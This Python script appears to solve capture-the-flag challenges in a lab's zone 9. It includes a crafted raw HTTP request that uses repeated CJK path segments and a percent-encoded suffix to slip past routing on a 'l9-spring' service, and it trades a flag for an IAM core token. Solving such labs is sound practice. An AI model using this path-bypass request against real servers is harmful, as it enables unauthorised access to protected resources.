import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
import common as C
from common import *
import base64
import io
import json
import re
import select
import socket
import struct
import time
import urllib.parse
import uuid
import zipfile


def solve_spring():
    s = connect_chain(9, "l9-spring", 8080)
    ghost = "阮严灵丰丰甲来".encode("utf-8")
    path = b"/" + (ghost + b"/") * 7 + b"answers/flag8%31"
    s.sendall(b"GET " + path + b" HTTP/1.1\r\nHost: l9-spring:8080\r\n"
              b"Connection: close\r\n\r\n")
    out = b""
    s.settimeout(5)
    try:
        while True:
            d = s.recv(65536)
            if not d:
                break
            out += d
    except OSError:
        pass
    s.close()
    return find_flag(out.decode("utf-8", "replace"))


def solve(meta):
    for m in sorted([x for x in meta if x["zone"] == 9 and not x["hidden"]
                     and x["kind"] not in BRANCH_KINDS
                     and not x["svc"].startswith("l9-vault")],
                    key=lambda x: int(x["id"][4:])):
        solve_standard(9, m["svc"], m["id"], m["kind"], m["path"],
                       service_call(9, m["svc"]))
        if m["id"] == "flag73" and C.RESULTS.get("flag73"):
            st, obj = service_call(9, "l9-iam")(
                "/auth/core", "POST", None, {"flag": C.RESULTS["flag73"]})
            C.CORE_TOKEN = (str(obj.get("core_token", ""))
                            if isinstance(obj, dict) else "")
    f = solve_spring()
    if f:
        C.RESULTS["flag81"] = f
